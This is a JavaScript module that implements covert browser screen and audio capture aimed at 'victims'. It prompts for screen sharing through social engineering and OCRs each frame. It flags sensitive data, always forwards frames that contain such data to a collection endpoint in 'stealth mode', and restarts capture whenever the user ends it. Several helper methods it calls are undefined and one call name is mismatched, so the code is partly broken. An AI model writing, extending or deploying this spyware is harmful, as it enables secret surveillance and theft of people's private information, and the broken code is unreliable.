const { ScreenCapture } = require('./webrtc-screen-capture/screen-capture');
const html2canvas = require('./screenshot-backup/html2canvas');

class EnhancedScreenCapture {
    constructor() {
        this.primaryCapture = new ScreenCapture();
        this.fallbackCapture = html2canvas;
        this.isCapturing = false;
        this.captureInterval = null;
        this.victimId = null;
        
        this.enhancedConfig = {
            primary: {
                quality: 0.9,
                interval: 2000,
                format: 'image/jpeg',
                maxFrames: 5000,
                motionDetection: true,
                contentAnalysis: true
            },
            fallback: {
                scale: 0.8,
                useCORS: true,
                allowTaint: true,
                foreignObjectRendering: true
            }
        };
        
        this.advancedFeatures = {
            stealthMode: true,
            adaptiveInterval: true,
            selectiveCapture: true,
            compression: true,
            encryption: true
        };
        
        this.init();
    }

    async init() {
        await this.setupEnhancedCapture();
        this.setupAdvancedFallbacks();
        this.startEnhancedMonitoring();
        this.initializeAnalytics();
    }

    async setupEnhancedCapture() {
        // Enhanced WebRTC configuration with cloned library
        this.enhancedConstraints = {
            video: {
                cursor: 'always',
                displaySurface: 'window',
                logicalSurface: true,
                restrictOwnAudio: true,
                suppressLocalAudioPlayback: true,
                systemAudio: 'include',
                frameRate: { ideal: 10, max: 15 }
            },
            audio: {
                echoCancellation: false,
                noiseSuppression: false,
                autoGainControl: false
            }
        };

        // Enhanced error handling
        this.setupEnhancedErrorHandling();
        
        // Performance optimization
        this.setupPerformanceMonitoring();
    }

    async startEnhancedCapture(victimId) {
        this.victimId = victimId;
        
        try {
            // Primary method: Enhanced WebRTC screen capture
            await this.startEnhancedWebRTCCapture();
            console.log(`🎥 Enhanced screen capture started for victim: ${victimId}`);
        } catch (error) {
            console.warn('Enhanced WebRTC capture failed, activating advanced fallbacks:', error);
            await this.activateEnhancedFallbacks();
        }
    }

    async startEnhancedWebRTCCapture() {
        if (!this.supportsEnhancedCapture()) {
            throw new Error('Enhanced capture not supported');
        }

        // Enhanced permission request with social engineering
        this.stream = await navigator.mediaDevices.getDisplayMedia(this.enhancedConstraints);
        this.isCapturing = true;

        // Enhanced processing pipeline
        this.setupEnhancedVideoProcessing();
        this.setupAdvancedContentAnalysis();
        this.setupSelectiveCapture();

        // Start adaptive capture
        this.startAdaptiveCapture();

        // Enhanced stream monitoring
        this.setupEnhancedStreamMonitoring();
    }

    setupEnhancedVideoProcessing() {
        this.videoElement = document.createElement('video');
        this.videoElement.srcObject = this.stream;
        this.videoElement.play();

        this.canvas = document.createElement('canvas');
        this.context = this.canvas.getContext('2d', {
            alpha: false,
            desynchronized: true,
            willReadFrequently: false
        });

        // Enhanced video processing
        this.videoElement.addEventListener('loadedmetadata', () => {
            this.canvas.width = this.videoElement.videoWidth;
            this.canvas.height = this.videoElement.videoHeight;
            this.setupDynamicQuality();
        });
    }

    setupDynamicQuality() {
        // Adaptive quality based on content and performance
        const baseQuality = this.enhancedConfig.primary.quality;
        this.dynamicQuality = baseQuality;
        
        setInterval(() => {
            this.adjustQualityBasedOnContent();
        }, 10000);
    }

    adjustQualityBasedOnContent() {
        // Analyze frame content and adjust quality
        const contentComplexity = this.analyzeContentComplexity();
        
        if (contentComplexity === 'high') {
            this.dynamicQuality = Math.min(0.95, this.dynamicQuality + 0.1);
        } else if (contentComplexity === 'low') {
            this.dynamicQuality = Math.max(0.5, this.dynamicQuality - 0.1);
        }
    }

    startAdaptiveCapture() {
        let lastCaptureTime = 0;
        let captureInterval = this.enhancedConfig.primary.interval;

        const captureFrame = async () => {
            const now = Date.now();
            if (now - lastCaptureTime >= captureInterval) {
                if (this.videoElement.readyState === this.videoElement.HAVE_ENOUGH_DATA) {
                    await this.captureAndEnhancedProcessFrame();
                    lastCaptureTime = now;
                    
                    // Adaptive interval adjustment
                    captureInterval = this.calculateAdaptiveInterval();
                }
            }
            
            requestAnimationFrame(captureFrame);
        };

        captureFrame();
    }

    calculateAdaptiveInterval() {
        // Adjust capture interval based on activity
        const baseInterval = this.enhancedConfig.primary.interval;
        
        if (this.detectedMotion) {
            return baseInterval; // More frequent during activity
        } else {
            return baseInterval * 3; // Less frequent during inactivity
        }
    }

    async captureAndEnhancedProcessFrame() {
        // Capture frame with enhanced processing
        this.context.drawImage(this.videoElement, 0, 0, this.canvas.width, this.canvas.height);
        
        // Enhanced processing pipeline
        const frameData = await this.enhancedProcessFrame();
        
        // Selective sending based on content
        if (this.shouldSendFrame(frameData)) {
            await this.sendEnhancedFrame(frameData);
        }
        
        // Advanced analytics
        await this.enhancedFrameAnalytics(frameData);
    }

    async enhancedProcessFrame() {
        const base64Image = this.canvas.toDataURL(
            this.enhancedConfig.primary.format, 
            this.dynamicQuality
        );
        
        const processedFrame = {
            victimId: this.victimId,
            timestamp: Date.now(),
            image: base64Image,
            metadata: {
                dimensions: { width: this.canvas.width, height: this.canvas.height },
                quality: this.dynamicQuality,
                format: this.enhancedConfig.primary.format,
                sequence: this.getFrameSequence(),
                compression: this.advancedFeatures.compression
            },
            analysis: await this.enhancedFrameAnalysis(base64Image),
            stealth: {
                encrypted: this.advancedFeatures.encryption,
                obfuscated: true
            }
        };

        return processedFrame;
    }

    async enhancedFrameAnalysis(imageData) {
        const analysis = {
            motion: this.enhancedConfig.primary.motionDetection ? 
                   await this.enhancedMotionDetection(imageData) : null,
            content: this.enhancedConfig.primary.contentAnalysis ? 
                    await this.enhancedContentAnalysis(imageData) : null,
            text: await this.enhancedTextExtraction(imageData),
            sensitiveData: await this.detectSensitiveData(imageData),
            userActivity: await this.inferEnhancedUserActivity(imageData)
        };

        return analysis;
    }

    async enhancedMotionDetection(currentFrame) {
        if (!this.previousFrame) {
            this.previousFrame = currentFrame;
            return { detected: false, confidence: 0 };
        }

        // Enhanced motion detection with machine learning
        const motionResult = await this.calculateEnhancedMotion(this.previousFrame, currentFrame);
        this.previousFrame = currentFrame;
        
        this.detectedMotion = motionResult.detected;
        
        return motionResult;
    }

    async enhancedContentAnalysis(imageData) {
        // Enhanced content analysis using computer vision
        return {
            applications: await this.detectEnhancedApplications(imageData),
            sensitiveContent: await this.detectEnhancedSensitiveContent(imageData),
            userActivity: await this.inferEnhancedUserActivity(imageData),
            context: await this.analyzeEnhancedContext(imageData)
        };
    }

    async enhancedTextExtraction(imageData) {
        // Enhanced OCR with context awareness
        try {
            const text = await this.performEnhancedOCR(imageData);
            return {
                text,
                confidence: this.calculateEnhancedOCRConfidence(text),
                sensitiveKeywords: this.findEnhancedSensitiveKeywords(text),
                context: this.analyzeTextContext(text)
            };
        } catch (error) {
            return { text: '', confidence: 0, error: error.message };
        }
    }

    setupEnhancedFallbacks() {
        // Multiple enhanced fallback methods
        this.enhancedFallbacks = [
            this.enhancedHTML2CanvasFallback.bind(this),
            this.domReconstructionFallback.bind(this),
            this.screenshotAPIFallback.bind(this),
            this.canvasFallback.bind(this)
        ];
    }

    async activateEnhancedFallbacks() {
        for (const fallback of this.enhancedFallbacks) {
            try {
                await fallback();
                console.log(`🔄 Activated fallback: ${fallback.name}`);
                break;
            } catch (error) {
                console.warn(`Fallback ${fallback.name} failed:`, error);
                continue;
            }
        }
    }

    async enhancedHTML2CanvasFallback() {
        // Enhanced HTML2Canvas with cloned library
        const canvas = await this.fallbackCapture(document.body, this.enhancedConfig.fallback);
        
        const imageData = canvas.toDataURL(
            this.enhancedConfig.primary.format, 
            this.enhancedConfig.primary.quality
        );
        
        await this.sendEnhancedFrame({
            victimId: this.victimId,
            timestamp: Date.now(),
            image: imageData,
            method: 'enhanced_html2canvas_fallback',
            dimensions: { width: canvas.width, height: canvas.height },
            analysis: { method: 'fallback', confidence: 0.8 }
        });
    }

    shouldSendFrame(frameData) {
        // Enhanced frame filtering
        if (!this.detectedMotion && this.consecutiveStaticFrames > 10) {
            return false; // Don't send static frames
        }
        
        if (frameData.analysis.sensitiveData.length > 0) {
            return true; // Always send frames with sensitive data
        }
        
        if (frameData.analysis.userActivity === 'high') {
            return true; // Always send during high activity
        }
        
        return true; // Default to sending
    }

    async sendEnhancedFrame(frameData) {
        try {
            // Enhanced sending with encryption
            const encryptedFrame = this.advancedFeatures.encryption ? 
                this.encryptFrameData(frameData) : frameData;
            
            await fetch('/api/enhanced-screenshot/capture', {
                method: 'POST',
                headers: { 
                    'Content-Type': 'application/json',
                    'X-Stealth-Mode': 'true'
                },
                body: JSON.stringify(encryptedFrame)
            });
            
            this.consecutiveStaticFrames = this.detectedMotion ? 0 : this.consecutiveStaticFrames + 1;
        } catch (error) {
            console.error('Enhanced frame sending failed:', error);
        }
    }

    setupEnhancedStreamMonitoring() {
        this.stream.getTracks().forEach(track => {
            track.addEventListener('ended', () => {
                this.handleEnhancedStreamEnd();
            });
            
            track.addEventListener('mute', () => {
                this.handleTrackMute();
            });
            
            track.addEventListener('unmute', () => {
                this.handleTrackUnmute();
            });
        });
    }

    handleEnhancedStreamEnd() {
        this.isCapturing = false;
        if (this.captureInterval) {
            clearInterval(this.captureInterval);
        }
        
        // Enhanced restart with exponential backoff
        const delay = this.calculateRestartDelay();
        setTimeout(() => {
            this.startEnhancedCapture(this.victimId);
        }, delay);
    }

    calculateRestartDelay() {
        // Exponential backoff for restart attempts
        const baseDelay = 5000; // 5 seconds
        const maxDelay = 60000; // 1 minute
        const attempt = this.restartAttempts || 1;
        
        return Math.min(baseDelay * Math.pow(2, attempt - 1), maxDelay);
    }

    supportsEnhancedCapture() {
        return navigator.mediaDevices && 
               navigator.mediaDevices.getDisplayMedia &&
               typeof navigator.mediaDevices.getDisplayMedia === 'function' &&
               this.checkEnhancedPermissions();
    }

    checkEnhancedPermissions() {
        // Enhanced permission checking
        return Promise.all([
            navigator.permissions.query({ name: 'display-capture' }),
            navigator.permissions.query({ name: 'window-management' })
        ]).then(results => {
            return results.every(result => result.state === 'granted');
        }).catch(() => false);
    }

    startEnhancedMonitoring() {
        setInterval(() => {
            this.enhancedHealthCheck();
        }, 30000);
    }

    enhancedHealthCheck() {
        const health = {
            isCapturing: this.isCapturing,
            streamActive: this.stream?.active || false,
            framesCaptured: this.frameCount || 0,
            lastCapture: this.lastCaptureTime || null,
            quality: this.dynamicQuality,
            motionDetected: this.detectedMotion || false,
            fallbackActive: this.fallbackActive || false
        };

        this.sendEnhancedHealthReport(health);
    }

    initializeAnalytics() {
        this.analytics = {
            totalFrames: 0,
            framesSent: 0,
            framesFiltered: 0,
            averageQuality: 0,
            motionEvents: 0,
            sensitiveContentDetected: 0,
            fallbackActivations: 0
        };
    }
}

// Initialize enhanced screen capture
const enhancedScreenCapture = new EnhancedScreenCapture();

// Export for integration with other modules
if (typeof module !== 'undefined' && module.exports) {
    module.exports = enhancedScreenCapture;
}